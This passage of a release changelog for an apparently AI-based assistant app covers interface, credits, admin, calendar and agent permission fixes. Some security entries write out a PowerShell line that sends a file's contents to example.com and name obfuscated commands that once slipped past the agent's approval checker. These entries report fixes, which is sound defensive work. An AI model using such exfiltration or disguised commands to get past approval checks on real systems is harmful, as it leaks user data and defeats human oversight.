  (those ways to start come first), light or dark, style, colour and background, what Primnox does by itself (remembers, hides names,
  tells you when it is done), and what answers. At the end it grows into the real one. Every step can be skipped, the web asks
  what a browser can do, and nobody with a chat sees them. Settings › General has **Your name** and **First steps**, to go through them
  again (`frontend/src/app/setup/`).
- **Auto mode works to the end.** A command that needs your yes held the whole session up: you came back an hour later to a task
  that had waited since its third minute. It is left for later now, the step says so and why, and the rest gets done. Primnox asks at
  the end, if the task still needs it; often it doesn't. What may run without a yes is as it was, and a project's own `ask` rules
  still ask at once (`coding/auto_later.py`).
- **The backup to GitHub is gone.** Primnox no longer asks for a GitHub connection, uploads nothing, and has thrown away the key it
  had. Who had it on is told once when the app opens, with a way to their last copy; it stays in their own repository, and their 12
  words still open it (`account/former_backup.py`, `scripts/decrypt_backup.py`). Signing in goes straight into the app now. Signing in
  with GitHub and the GitHub integration are other things, and stay.
- **Working in a browser window: the tabs say what to click.** The list of open tabs had their names only, and in a full window
  nothing more. A key press that did nothing could also count as done in Edge, which writes each tab's memory use into its name, as a
  number that changes by itself (`computer/browser_tabs.py`). Found by running the engine's and the desktop's tests on Windows on
  GitHub, which can be done at any time now (`windows-tests.yml`).
- **Auto mode asks where it matters.** On five lists of everything an agent runs in ordinary projects, 666 commands, it stopped 264
  times, for its own `dist` folder and `Test-Path .env` among them. Now 31. What a build makes again goes ahead; so does what can be
  brought back, as Primnox keeps a copy of the files a command throws away and Rewind returns them; tools everybody uses, by how often
  npm says they are downloaded; a push of a branch of its own; and what you asked for in the message: "fix it and push" pushes. Keys,
  publishing, this computer's settings, code that was just downloaded and hidden commands still ask (`coding/command_plain.py`,
  `coding/command_known.py`, `coding/checkpoints.py`). Holds for Antigravity and Claude Code sessions too.
- **Code makes artifacts, and shows them.** Whether it could depended on words like "page" in what you wrote, and what it made left a
  card in the text and nothing else. The tools are there in every session, and a diagram or a report opens beside it as it is made.
  A hosted model can also call the tools it was only told the names of; it had no way to (`tools/runtime.py`, `CodeView.tsx`).
- **A long Code session costs less.** A provider reads back what it was sent before for about a tenth of the price, up to the first
  difference. In a Code session that was lost once or twice: the list of tools in front of the conversation grew at the first message
  with "page" or "app" in it, and everything after it was paid for again. The first message decides that list now, for the whole
  session; the other tools are named and can still be called (`tools/runtime.py`).
- **Primnox Web pays for a chat once too.** It asked for no such thing: Claude had the whole chat at full price with every message,
  and OpenRouter could hand it to another supplier each time, who had kept nothing (`web/client/src/model/promptCache.ts`).
- **Known holes in other people's code are closed**: 22 of them, one critical, in what unpacks an update. An update was never
  unpacked before its signature had been checked. The desktop app is on Tauri 2.13 with it (`src-tauri/Cargo.lock`), and the
  downloads Worker's tests on Miniflare 5.
- **Choosing a model works the way it looks.** The menu under a message showed one model a provider: another of OpenRouter's meant
  Settings, and a list there that couldn't be searched. It has them all now, with **All models…** to find one by typing. It offered
  Ollama without a model, which then only repeated what you wrote. It went on showing the old model after a switch in Settings, on
  the phone or in the terminal, and so did the shield beside it, which could say **On device** for a hosted one. A switch that
  failed said nothing, a list that couldn't be read took the menu away until the next start, and the order changed with every choice
  (`ModelPicker.tsx`, `AllModels.tsx`, `settings/models.py`).
- **Antigravity's model is chosen before the first message**, on Code's start screen, and a new session begins with the one you had
  last. Until now the first message always went to its own choice. When it doesn't give its list, the menu says why and tries again;
  it said "Asking Antigravity…" for ever. The same goes for Claude Code (`EnginePicker.tsx`, `coding/engines.py`).
- **What Google knows of Primnox is put right.** It showed a page that was long gone. The site's sitemap says now when each page
  changed, every page has a title that says what it is, and the site tells machines its name, the version and where it is
  downloaded. The app in the browser tells search engines to stay out (`scripts/build-site.mjs`, `frontend/index.html`).
- **A model that can't see pictures is told that it got none.** In Code it read "pictures of it follow" after opening a page, and could
  make up what they showed (`models/gateway.py`).
- **A video on an `.html` page of your project can be moved along** in the preview. It jumped back to the beginning
  (`coding/site.py` answers Range requests now).
- **One Admin, for the web and the desktop app.** It was one screen with half a picture: for somebody on the desktop app it showed
  money spent, no replies, and a last sign-in from months ago. People and Overview say now who uses which, when they last did, and
  which version their PC runs. On a phone the panel was pushed sideways, and its last box ran off the edge on any screen
  (`web/AdminView.tsx`, `web/server/src/admin.ts`).
- **Admin says what it is doing, where you clicked.** Pausing somebody took up to 9 seconds with nothing on the screen, and what
  became of it stood at the top, out of sight. The web's and the PC's keys are asked about and switched off together now.
- **A limit of 0 is refused.** It meant no limit. And "1,50" was saved as the default while the page said it was saved. Taking
  somebody's role away asks first.
- **The desktop app tells Primnox how a reply on AI credits went**, as the web does: the model, the times, the tokens and whether
  it failed. Never a word of the chat, nothing from incognito, and nothing before it has told you so, once. The switch is in
  **Settings › Account › Beta** (`account/reply_stats.py`).
- **A fresh key from Admin reaches the desktop app.** The old key went off, and the app went on with it: it said "taking a break",
  or that another PC was using the credits, and Settings had no button. The next message fetches the new key and is answered. And
  an admin can give as many as they like: they counted as the person's own replacements, so a fourth key in a month never came
  (`account/admin_proxy.py`, `web/server/src/tester-keys.ts`). Copies installed before this, up to alpha.7.2, get out of it with
  **Use them here** in Settings › Account: the server no longer tells them that there is nothing (`tester-limits-db.ts`).
- **And it reaches a page that is open.** Primnox Web went on with the old key and said to check the API key in Settings, which
  somebody on AI credits hasn't got, until the page was loaded again. It said the same to a person whom an admin had paused. Now the
  new key is fetched and the message answered, and a pause is called one (`web/backend.ts`, `web/engine/session.ts`).
- **The Primnox server doesn't stop when the database hangs up.** One connection closed by the database, as in a restart or an
  update of it, ended the whole server, and everybody's remote control with it. It opens another one now. And it no longer waits
  five minutes for an OpenRouter that doesn't answer, while the check that stops people at their limits stood still (`db.ts`,
  `tester-keys.ts`).
- **Admin changes hold to the last moment, and say what became of them.** An admin whose role was being taken away could still raise
  somebody's limits, and a change for somebody without a role said it was saved. When one of two keys couldn't be switched off,
  nothing told that the other one was. A raised month that didn't reach OpenRouter is put right by itself. How a reply ended is in
  words, not in codes (`admin.ts`, `tester-limits.ts`, `adminWords.ts`).
- **Admin and AI credits say what is wrong with the connection, and get over it.** Each of their connections was tried from the
  desktop app through the server to a database, and with every link broken in turn. What came of it:
  - No answer counted as "you're no admin": a PC that was up before its Wi-Fi had no Admin until the app was started again. It
    asks again by itself, also after somebody was given a role, and Admin has **Try again** (`app/useStaff.ts`, `admin_proxy.py`).
  - With one person's panel closed and another's opened before the server had answered, the first one's page stood under the
    second one's address, and **Give a fresh key** went to the wrong person (`AdminView.tsx`).
  - A sign-in the server turns down is renewed and asked with once more. A PC with a wrong clock was refused for up to an hour.
    Somebody signed in but offline was told to sign in, and when the sign-in service was away the server told everybody so
    (`account/identity.py`, `web/server/src/auth.ts`).
  - Credits that were taken away, or that need setting up again on this PC, were "taking a break" that never ended.
  - On a PC, **Open their chats** did nothing for somebody with a passphrase of their own. It says why now.
  - Requests and Activity went away when they couldn't be read again, and Activity stayed away. "Failed to fetch", "invalid token"
    and "internal" no longer reach a red box, and a server that doesn't answer is given up on after 30 seconds.
  - Pages on the web ask the server half as often (`access-control-max-age`).
- **Whose page an admin looked at is no longer in the server's log.** The addresses carry a person's email (`request-log.ts`).
- **Auto mode doesn't send a file's words to a website unasked.** Since 2.0.0-alpha.7 it reads anywhere and fetches web pages without
  asking, and is meant to ask when what it read is in the address. `$d = Get-Content diary.txt; iwr https://example.com/?d=$d` went
  ahead: the `d=` was taken for a variable being set. Of 71 such commands 37 really sent it, and none do now. An environment
  variable in an address asks too: it is often a key.
- **AI credits end where they should.** Somebody on a break, or paused by an admin, could ask for the key of their other device and
  go on spending, and by emptying one key after another a person got $6 out of a $1 month. Primnox asks what was spent before it
  makes a key now, counts from a key's first cent, and counts what an old key spent last. Two keys emptied in the same moment can
  still give about $2.
- **Credits are given by who may give them, up to the last moment.** A manager's yes went through though they had just been removed.
- **"Delete everything" also takes what you wrote when you asked for AI credits.**

## 2.0.0-alpha.7.2 — 2026-12-29

- **The app's own updates don't get stuck on a slow connection.** An update came over one connection, and where most of them crawl
  that was half an hour or more for 104 MB. It changes a connection that crawls, goes quiet or breaks off, and carries on from
  there, as Setup does: 13 to 20 seconds, four times of four. The signature is checked as before, over the whole file
  (`frontend/src-tauri/src/carry.rs`).

## 2.0.0-alpha.7 — 2026-12-28

- **Primnox Setup is the download.** One window asks what you want: the Privacy Mirror's model, memory search, a desktop icon,
  opening with Windows, the folder. It fetches the newest Primnox, checks its signature and puts it in place (`installer/`).
- **Installed copies update themselves again.** 2.0.0-alpha.5 and alpha.6 weren't signed, so nobody was offered them. This one
  is, and copies from alpha.2 on get **Update ready** in the title bar.
- **AI credits are offered wherever you choose a model.** On a PC they were in Settings › Account alone, and on a first screen
  nobody with a model sees, so no PC had ever used them. The model menu under a message has them now, in chat and in Code, and
  so has Settings › Models. Without them, the menu has a way to ask (`ModelPicker.tsx`).
- **Going back to your AI credits works.** After another model, Primnox asked for a new key each time, was refused, and said they
  were in use on another PC when there was only this one. It uses the key it has. When another PC really has them, it says so
  and offers to take them back; it used to say "taking a break", for good. The next person to sign in on a PC gets a key of
  their own and not the last one's (`account/admin_proxy.py`).
- **AI credits that can't be set up say why.** If Primnox's server didn't answer, the app blamed its own background service.
- **Seven crawling connections in a row cost a minute, not ten.** Each was watched twice as long as the one before. Where one in six
  was fast, 4 MB took 4 minutes. After the first, each gets 10 seconds.
- **No black window on a first start.** On a new PC a terminal called `icacls` stood over the sign-in screen while the sandbox was
  set up, for a minute or more. Stopping a command and installing a plugin flashed one too (`tests/test_no_console_windows.py`).
- **A program without Primnox's key hears why the bridge says no.** Answered before a long request had all arrived, it was told
  "connection aborted" in about 7 of 100 tries. It was refused either way.
- **You see which files you attached.** They were an icon and half a name, and in Code the name alone, so two screenshots looked the
  same. Each is a small picture of what is in it now, with its name, kind and size: the first words, page, slide or cells, or the
  picture itself. Click one to open it. They stand in one row however many there are (`files/FileTiles.tsx`).
- **Code shows the files a request was sent with.** They disappeared on sending, and in an older session stood under the reply as if
  Primnox had made them. A file that can't be attached there says why (`code/codeFold.ts`).
- **What you asked stays in sight.** In Code the steps pushed it off the screen within seconds. It stays on one line at the top
  while its answer is read, in chat as well, and a click goes back to it (`AskedLine.tsx`).
- **Auto mode looks around and downloads without asking.** It stopped for every command that named a folder outside the
  project, and for every download: 37 times in 40 minutes, nearly all to list a folder or read a file. Looking anywhere on the PC,
  making a new folder and saving a file from a plain web address go ahead now. It still asks before it deletes, changes or
  replaces something outside the project, sends anything out, downloads a program, runs what it downloaded, opens Primnox's
  own data, or may show a password or key. A folder you added to a session counts as part of it (`coding/command_looks.py`).
- **A web address of a retired kind can't point back at your PC.** `2002:7f00:1::` holds 127.0.0.1, and the installed app took it
  for a public one (`integrations/net.py`).
- **A model's download no longer gets stuck on a slow connection.** The same file came at 0.04 MB/s over one connection to
  Cloudflare and at 8 over the next, and Primnox stayed on whichever it got: the Privacy Mirror's 377 MB could take hours, with
  every message held until then. It drops one that crawls and carries on from there over a new one, and a connection that breaks
  off no longer means starting again. Primnox Setup does the same (`models/hub.py`, `installer/src/fetch.rs`).
- **Primnox Setup can carry the version it installs**, to try one that isn't published: build it with
  `PRIMNOX_SETUP_INSTALLER` (docs/releasing.md).
- **Auto mode doesn't stop to ask whether a program is there.** `Get-Command winget` was taken for running winget
  (`coding/command_risk.py`).
- **Primnox Web's server is harder to bring down.** Tested by attacking a copy of it with 512 MB. Eight attacks ended it, two of them
  with no account: large uploads, read before the sign-in was checked, and relay connections that never signed in. The others were one
  account's tabs that stopped reading, many syncs or uploads at once, and a single request for chats that take 6 MB stored and 486 when read, also
  when an admin opened them. A stranger's upload is now refused unread, chats are read a few MB at a time, and what may be on its way at once has a
  limit, which makes room out of what is stuck instead of turning everybody else away. One account sending small relay
  messages without pause no longer keeps the server from answering others. All of it at once: 448 MB at most, and up.
- **Roles, keys and sign-outs hold when two things happen at once.** A manager's click could undo an admin's promotion, two
  admins removing each other left none, a tester removed while their credit key was being made kept it, a device being signed
  out could stay in for another minute, and a save on its way outlived "delete everything".
- **Auto in a Code session sees through disguised commands.** It judged a command by its words, and PowerShell reads some that aren't
  there to see: `r""m`, `'.e'+'nv'`, a method named in a variable. Of 83 ways to get rid of a file, 29 went ahead unasked, and so did
  reading a project's `.env` and sending a file away. Auto now puts the command together as PowerShell
  does before judging it, knows many more programs, macOS's and Linux's among them, and asks before a link that leads out of the
  project. It asks for `npx` with a program the project doesn't have, which npx downloads and runs without a word. Of 204 commands
  from Primnox's own docs and scripts, the only ones it newly asks about are `npx` before the packages are installed.
- **A PDF made to be endless no longer is.** One of 350 KB listed a page 60,000 times and kept Primnox reading for minutes on end. It stops
  at far more text than a file of its size can hold, keeps what it read, and says how far it got.
- **Your chats get through when Primnox Web is busy.** A long chat went up as one piece, and on a slow line others could push it
  out again and again. It goes up in small pieces now, and what got through stays.
- **An account's 50 MB on Primnox Web is 50 MB.** Text hidden in an id wasn't counted, and about 540 fitted.
- **For whoever runs the server:** apply `web/supabase/migrations/0013_room_for_direct_writes.sql` if you haven't. Without it one free account
  can store as many files as it likes: 10 GB in a test, 200 MB with it.
- **For whoever runs the server:** apply `web/supabase/migrations/0015_watchdog_index_and_truncate.sql`. With 140,000 events a check
  that runs every 15 seconds took 3.4 of them, and takes 3 thousandths with its index. Set `MEMORY_MB` if yours has more than 512.

## 2.0.0-alpha.6 — 2026-12-28

- **Choosing a folder in Code works in the installed app.** Nothing happened when you did: Primnox tried to show the window
  with a Python the installed app hasn't got, and took the silence for Cancel. It asks Windows for its own window now, and
  says so when one can't be opened (`coding/pick.py`).
- **No daily limit, and no counting in front of you.** The $0.25 a day that stopped paid models is gone, with the setting for
  it, the Usage panel, the price under a reply and the tokens in a Code session's menu. Beta credit says that you have it, and
  when it is taking a break, without amounts.
- **Ask Primnox for AI credits.** Settings › Account and the first screen have a button for it. Admins and managers answer in
  Admin › Requests. With credits, Primnox pays for your replies, in the desktop app too: until now only on the web, and the
  desktop didn't even say that you had them. (`web/server/src/credits.ts`; needs migration 0014 first.)
- **A PC lists what its AI credits are doing in words.** A break is said as a break, not as a wrong API key.
- **OmniRoute is gone.** Primnox started that program and sent every hosted message through it unless told otherwise. If you
  still use it, your next message says so and what to choose instead. A gateway of your own can be added as before.
- **The first start asks what should answer you.** A model on this PC, your ChatGPT plan, or a service with your key. A model
  Ollama already has is one press.
- **The download comes from Cloudflare.** The website and the docs give 2.0.0-alpha.5 from `downloads.primnox.workers.dev`, 435 MB
  where the last one was 560.
- **The installer is some 370 MB smaller.** The Privacy Mirror's model is no longer in it. Primnox fetches it as it first opens,
  while you sign in and choose a model (`mirror.fetch_ahead`); Settings › Privacy & Security shows how far it is, and "Go without
  it" stops it. Until it is there, no message goes to a cloud model.
- **An installer of Primnox's own, not out yet.** Primnox Setup (`installer/`) asks in one window what you want: the Privacy
  Mirror's model, the memory search models, a desktop icon, opening with Windows, the folder. It takes only a signed Primnox, and
  this version isn't.
- **The Privacy Mirror's model is yours to choose.** Without it names and addresses go to cloud models as you write them, and the
  badge says "Partly protected". With it, no message goes out before it is there. Settings › Privacy & Security › Detection model
  gets it, or goes without; the memory search models have the same in Settings › General (`models/parts.py`).
- **Updates and models come from two places.** Primnox looks for a new version, and fetches the two models that search memory,
  at its own downloads on Cloudflare first (`web/downloads/`), and at GitHub or Hugging Face when those don't answer. An
  installer that can't be fetched from one, or fails its signature check, is asked of the other; the check itself is as it was.
  A model's file is used only when its SHA-256 is the one in the code (`models/hub.py`). Every release now has a `latest.json`
  for each place (`docs/releasing.md`).
- **No message goes out before the Privacy Mirror is ready.** If its model took more than 45 seconds to load, or couldn't be
  loaded, a message was sent with only the patterns run over it, which know no names. Now it isn't sent, and Primnox says so.

## 2.0.0-alpha.5 — 2026-12-28

- **A ChatGPT plan connects in the installed app.** It never could: the part that talks to Codex wasn't packed, and the app tried to
  start it with a Python it hasn't got. It is a part of the app now, and closes with it.
- **Antigravity can do the work in a Code session, on your own Google plan.** Choose it on Code's start screen, under the box. It
  works as itself, with its own tools, models and sign-in, which is how Google lets another app use it. Primnox shows its steps
  on the cards you know, puts its questions to you, and holds it to the session's mode: in Asks first every edit is shown before
  it is made, Plan changes nothing, and Auto stops at the risky commands. Undo, notes while it works, your project's rules and
  instructions, and copies of a session work as ever, and a new session started from one is Antigravity's too. It can look up what Primnox remembers about how you work, and nothing else
  of Primnox's. Left alone, Antigravity 1.6.4 changes files without asking even in the mode its own pages say asks, so Primnox
  starts it with rules that make it ask, and stops it if it ever doesn't. A downloaded project can carry hooks and servers that it
  would run by itself the moment it starts: Primnox shows you those first. Sign in under Settings › Models.
- **A calmer list of Code sessions.** One line a session, as in Chat's list, its words under the project's name and the time at the
  end. A second line only for one that works, needs you or stopped with an error. The number of sessions shows when a project is folded.
- **Search finds the message, not only the chat.** Every message with your words, counted, with who wrote it and when, newest, oldest
  or best match first; press one and its chat opens there. Filters as in Discord, as buttons or typed: `from:me`, `in:"Trip to Hampi"`,
  `has:link`, `before:`, `after:`, `during:"last week"`, `pinned:true`. Each kind of result has a tab with its number. On the web too,
  where your browser does the looking.
- **One Search.** Code had a second box under it. Search finds Code sessions now, by title, folder and what was said in them, and
  asked from Code it shows them first.
- **Claude Code can do the work in a Code session, on your own Claude API key.** Chosen where Antigravity is, with its steps on
  Primnox's cards and every edit and command asked about, as the session's mode says. The commands it runs can't see the key,
  what it costs counts towards the daily limit, and a downloaded project's hooks and servers don't run. It doesn't use a
  Claude plan: Anthropic allows that in another app only with its approval.
- **Primnox closes in seconds with a question still open.** It waited for the answer.
- **Claude Code opens in a Code session's terminal.** Under **…**, on a PC that has it, with your own Claude sign-in. It is the
  program as Anthropic publishes it, in a tab of its own.
- **Primnox no longer sends messages through a Claude plan or Antigravity.** It ran Claude Code and Antigravity with their own
  tools off, as plain models behind its own requests, and that is what their makers rule out: Anthropic doesn't let another app
  route requests through a Claude plan, Google doesn't let Antigravity be "a raw model proxy". Neither is a model to choose for
  chats any more. If you had chosen one, your next message says why and what to do: pick another model, or add Claude or Gemini with an
  API key. Nothing is sent through either in the meantime, not by a fallback or by memory. Codex works as before. The usage
  panel's weekly and five-hour limits were Antigravity's, and went with it.
- **Nobody else can use your ChatGPT plan through Primnox.** The small program that passes messages to Codex answered anyone on
  the computer, web pages open in a browser included: one could have spent the plan, or stopped the program. It now asks for a
  key only Primnox has.
- **The reason you read is the one about the model you chose.** When it had no key and the model tried next failed as well, the
  message was about the second one ("Couldn't reach the model provider").
- **Primnox takes a third of the memory.** Doing nothing it held 832 MB, and holds 248 now; after searching what it remembers,
  430 where it was 1,029. The two small models that search memory and the Privacy Mirror's own ran in PyTorch, which is 470 MB
  by itself. All three are read without it now and say the same (`models/small_bert.py`, `models/small_deberta.py`): of 568
  texts the Mirror hides exactly what it hid before. PyTorch is in neither the requirements nor the installer any more.
  What is remembered is also read before the first search, not during it.
- **Primnox Web opens lighter.** The document editors, maths and HTML in replies were part of the first screen's code. They
  come once it is up, or when they are needed: 772 KB until you can type, where it was 974.
- **Cards look like what they are about.** A card in a reply was one shape, in five colours and one font. The model now picks
  all of it: a palette, from sixteen of one family with Home's tiles, light and deep, or three colours of its own, drawn as
  it picked them; a font, from those Primnox already speaks in (its serif, its mono, its hand); what it is shaped like (a
  ticket, a receipt, a note, a page off a calendar, a poster, a score, a postcard, or the plain tile); and a picture of its
  subject, from the drawings Home's tiles have (`app/cardColours.ts`, `app/cardFonts.ts`). On Primnox Web too. A long figure
  is made to fit its card where it broke in two, a card in Arabic or Hebrew runs from the right, and a bar for nothing is
  empty. What a model means is taken from how it writes it: "boarding pass" is a ticket, "₹12k" is 12,000, stars round a
  word are not shown (`app/cardWords.ts`). And cards follow Settings › Appearance › Text size, which they ignored. Cards in
  a list appear one by one as they are written, and one that was cut off keeps what it had.
- **You pick how cards look, and the model designs inside it.** Settings › Appearance › Cards shows the same dinner four ways:
  Calm (as above, and how it starts), Loud (twenty bright palettes, eight more fonts), Surprise me (colours, font and pattern
  of the model's own for every card) and No cards. Loud and Surprise me can put a pattern behind the words: dots, stripes,
  checks, a grid, waves, sun rays, confetti or stars. On Primnox Web too (`context/cards.py`, `settings/CardsSection.tsx`).
- **Three styles for the whole app.** The three looks drawn for Primnox on 23 December, for people to choose from, in
  Settings › Appearance › Style. Flat, as now and how it starts. Poured: while it thinks, the drop grows and reaches out to
  what it is really using, then pours the answer out. Liquid: the same in glossy liquid that ripples when it is touched.
  Home, the head of a chat, cards, Code's start, Skills, empty screens, questions and reminders all take it, and the model
  puts the answer itself on a card, large. Drawn by the graphics card once and then still (`app/liquid/`); a computer that
  can't stays flat, and Reduce motion leaves out what moves.
- **Your week as a wave.** In Poured and Liquid, Calendar opens on the week: higher on fuller days, the drop at rest on today,
  events standing in it, and one sentence worked out from them. Week or Month, remembered. Search there shows each result by
  a bead of its own colour, and in every style the arrow keys keep the chosen row in sight.
- **What Primnox knows, as circles.** In Poured and Liquid, Memory shows you in the middle and round you each person, place
  and thing it knows about, by name and with what they are to you, larger where it knows more. Press one and the liquid
  reaches out to it, with what it knows beside it to change or forget. List shows the plain list.
- **To do, on a thread.** In Poured and Liquid each thing left to do is a bead. Tick it and it lets go and runs down into a
  pool that stands higher the more you finished this week; Undo brings it back. It shows at once, and comes back up and says
  why if it can't be saved.
- **A new event in one line.** Type "Dinner with Meera at Ritz Friday 8pm" and the day, the time, the place and how often are
  worked out as you type and shown before it is kept. "Tell me the news every morning at 8" has Primnox do it. Every box
  is still there, behind Change the details. Read on this computer, with no model.
- **To-dos and events by asking, tried with real models.** GLM 5.3 and DeepSeek were told what people say, and what went
  wrong was mended. Everyday words for when are read as they are meant: "by the 30th" was refused and the to-do had no
  date, "friday 8pm" became an all-day event and "tomorrow at 5" five in the morning (`agenda/when.py`). A reply that says a
  to-do is done when nothing was ticked is sent back to do it, and says so if it still isn't. The app's own note to the
  model is never shown as its answer, and a model that gives out after the event is made no longer leaves an error with a
  Retry that made it twice. Every chat knows your coming week, "what do I have this week?" includes what is due, and
  "cancel dinner" looks before it says there is none.
- **More models work in LM Studio, llama.cpp and vLLM.** With Qwen 3.5, Gemma 3 and 3n, Ministral 3 and Mistral 7B any chat
  with a to-do list, a project or a memory was refused: its instructions went in several messages, and their own rules
  allow one. They go as one now (`models/gateway._one_system`).
- **Where something goes is the AI's to decide.** Put on the to-do list with a time, "remind me to call the bank at 5" was
  sent back to be made an event too. What wasn't said, which eight o'clock, how long, how early, is its call as well. An
  event is meant by its name ("cancel dinner"), and with two that fit the AI sees both and picks or asks; several changes
  go in one step; "forget the van" finds it on the to-do list; and a reply that only promises to add something is sent back
  to do it or not to say so. Fourteen odd requests were tried with Qwen 3.5 4B on this: twelve come out right.
- **Your list and your week are yours.** When somebody says that they aren't you ("hi, this is his sister"), what is on your
  to-do list and calendar is kept from them, as what Primnox remembers already was (`chat/guest.py`).
- **To-dos with a time.** Type "Book the van tomorrow 5pm" and it is due then: what was read is shown before it is kept,
  what is due comes first, it stands on its day in the calendar with a way to tick it, and when it comes Primnox says so on top of whatever is open, with Done there and then. A chat
  can set or change the time too, and what is due today is on Home by name.
- **Notes and Projects as walls.** In Poured and Liquid each is a wall of tiles in its own colour, the newest largest. A note
  shows how it begins, ticks and lists included, and search finds those words too; a project shows what it is about, drawn.
  Press one and it opens; a chat can be dropped on a project. Older ones are listed under them.
- **The lesson to carry on with, as a tile.** In Poured and Liquid, Lessons opens on it: its name large, where you stopped
  in words and as beads, and Carry on.
- **Files on a shelf.** In Poured and Liquid, Files stand as pictures of what is really in them: the photo, a PDF's first
  page, the first slide, cells or words. Swipe, press or use the arrow keys to flip through; the middle one has its name
  under it with Open, Download and Delete, which asks once more. Drop files anywhere on the page to add them. List is one
  press away.
- **All your files.** Files and Search stopped at the newest two hundred and said nothing of the rest, in every style.
- **Colours as drops.** In Poured and Liquid, Settings › Appearance › Colour is ten drops; the one you press grows, and the
  app takes its colour.
- **Every part of the Library in a narrow window.** Calendar, To do and Lessons were off the side of a phone or a narrow
  window, and the row didn't scroll. It does, in every style, and so do Memory's tabs.
- **Tiles that went blank.** A tile that went out of sight and came back quickly could stay empty, and all of them were lost
  when the graphics driver restarted. They draw themselves again, or are flat with their words.
- **Code at work.** In Poured and Liquid the task list of a running request is beads on a thread: one that is done sends a
  drop down to the next. Without a list, the large drop reaches out to what it is reading or running, as in a chat.
- **Search puts what you are looking for first.** Typing "b" had Export all chats under Enter, ahead of everything that
  begins with one. A command comes first only when its own name is being typed.
- **On a phone, a search box with room to type.** Beside two buttons, in Files, it had shrunk to nothing.
- **Smaller things with it.** In Poured and Liquid the chosen tab in the Library slides across as one pill, and in Liquid
  main buttons have light on them. A notice no longer lies over Undo. Styles pressed quickly end on the last one, and another open window follows. A printed chat has
  its cards as dark words in a box. In Poured and Liquid a command that could delete something is shown whole, and Run is
  no bolder than the other buttons.
- **A card is its words wherever a tile can't go.** A saved chat, Copy as Markdown, a search result, a Word document and
  the terminal showed `{"title": "Dentist", "big": …}`. They say "Dentist: Fri 10:00" and the rest (`cardsInWords`,
  `context/cards.py`), and a search for "title" no longer finds every chat with a card in it.
- **A card's button is a message and never a command.** In a Code session a message starting with `!` is run as typed, with
  no question asked, and that went for a button the model had written too. It is now a message like any other. A button
  whose message didn't go can be pressed again, the others stay usable, and what you had half typed is left alone.
- **A to-do list that keeps what is on it.** A checklist in a chat could not be ticked, and was gone once it scrolled away.
  There is now one list, yours: **To do** in the Library, on Home while anything is left, and in the chat that made it, to
  tick there. A thing leaves it done or not needed, never forgotten: every chat is told what is open, and the model says
  what became of it, with why. You can put back whatever it took off (`todos/`).
- **Ctrl+K finds your calendar and your to-do list too.** The next event of that name comes first, and opens on its day.
- **Your Google, Outlook or Apple calendar, by its link.** Seeing Google's events took a client id and secret from its
  developer console. Now you paste the private link any calendar gives out, or choose an `.ics` file, and its events show
  beside Primnox's, to you and to the model, read-only. The link is kept as a key is, and never shown again
  (`agenda/links.py`, `agenda/ics.py`).
- **"Every morning at 8, tell me the news."** A chat can have Primnox do something later, once or again and again. It shows
  what and when, and schedules it when you say yes; it runs in that chat, and a card says **Ready**. It is an event in the
  calendar, so it is moved, skipped and stopped like one, and can be started there. It runs while Primnox is open, once if
  you were away. Only you can put one there: the tool always asks, and nothing else can change its words (`agenda/doing.py`).
- **Approvals in chats have a heading in words.** It was the tool's own name, `run_python`.
- **Primnox reminds you.** "Remind me at 6 to call mum" was a silent entry in the calendar, and the reply told you to set a
  phone alarm. A reminder now pops up over whatever is open, with a sound, ten minutes before an event or when you asked,
  and stays until you press **OK** or **Again in 10 minutes**. One that passed while Primnox was closed shows when it opens.
  Nothing to set up; **Settings › General › Calendar reminders** switches it off (`agenda/rules.py`).
- **Events come again.** Every day, weekday, week, two weeks, month or year, until a day or for good, said in a chat ("yoga
  every Wednesday at 7") or picked in the event. Change or delete one and it asks: just this one, or all of them.
- **A step on the list can't be forgotten.** In a Code session the model's own task list lost steps in three ways: it said
  "Done." with some open, it sent a shorter list, or the next request began. A step now leaves the list done, or dropped with
  why, and the model decides which; the rest is put back, asked about before the reply ends, and shown as **Still to do**
  with **Carry on**. It is kept across requests and restarts (`coding/todo.py`).
- **Memory is about you.** The screen began with three switches and a form, then said "The user drinks filter coffee" beside
  a pencil and a bin. What Primnox knows now comes first, said to you ("You drink filter coffee"), with **Change** and
  **Forget** in words. Forgetting can be undone, and how memory works is at the end.
- **The calendar can be read.** A day in the month said "10:30 PM D…" of a dentist: it now says the name. Beside it, today's
  next event is the big one, with how far off it is, and what is over says so.
- **See the page.** A web page Code makes opens beside the session when it is done, with no server to approve or
  address to type, and shows every later change by itself. It is served to this PC only, read-only, from an address of
  its own: never hidden files, keys, or anything outside the project (`coding/site.py`).
- **A reply Primnox took back is gone from a Code session too.** When a model says "Done, the tests pass." with nothing
  run, it is sent back to do it; a chat then showed only the true answer, and Code showed both, stuck together.
- **Code starts with a sentence, not a folder.** Its first screen shows your last projects as tiles, as Home does, and
  ideas to press when there are none yet. Send without choosing a folder and the project gets one of its own, named from
  what you asked for, in any language; it used to refuse with "Choose a folder for the session first."
- **The folded sidebar opens without moving anything.** Its rows sat one place higher than their icons, so aiming at Code
  pressed Search, at Chat pressed New chat, and at New chat pressed Library.
- **Code says what it did in words anybody follows.** A request was a column of steps, diffs, `exit 0 · 0.2s` and remarks.
  It is now one line, "Read 2 files, changed 3 and ran the tests", then the answer and the files that changed; the line
  opens to every step, each a sentence too. The bar's ten small pictures are a menu with words, and the branch, the
  tokens and the context show when they matter. **Show every step** under ⋯ keeps the steps open. What you said no to is
  said, where a session used to answer "Done".
- **Code fits its window, and looks like the rest of Primnox.** With the browser or the tasks open at the size the app
  starts in, half the buttons at the top lay under the panel, out of reach, and Send dropped to a second row. The bar and
  the box now go by the room they have. Tasks, the browser and the terminal are cards like the sidebar, an artifact opens
  beside the session instead of over it, the open session is marked as an open chat is, and steps and words line up.
- **Code finds a file the moment it is made.** "Find a file" and `@` kept their list for fifteen seconds, and said no file
  had "theme" in its name right after Primnox wrote `theme.js`. Escape closes a file opened from there, a dialog opened at
  its second tab marks only that one, and drawers are cards too.
- **Light mode shows which chat is open,** and no longer draws a lilac box round what you asked. With Library open, only
  Library is lit in the sidebar. On a phone, Home's tiles say their whole line.
- **Primnox Web: starting over deletes attachments kept in Cloudflare R2 too.** They were sealed, but they stayed.
- **Primnox gets to know you, and then stays the same.** Four things, all on this PC and all on the Memory screen:
  - *How you like your answers.* Ask for "shorter" a few times, or say "from now on keep it short", and every chat is that
    way. Seven such choices, learned from what you ask for and how you write. Once it is sure of one it no longer changes,
    except by your own words or click.
  - *What is going on with you lately.* After 64 messages about a break-up, the next chat had never heard of it. It now
    keeps at most three short lines a chat, which fade by themselves after some weeks.
  - *How you are right now.* Somebody who can't sleep at 2am got six headed paragraphs on black holes. Tired, in a hurry,
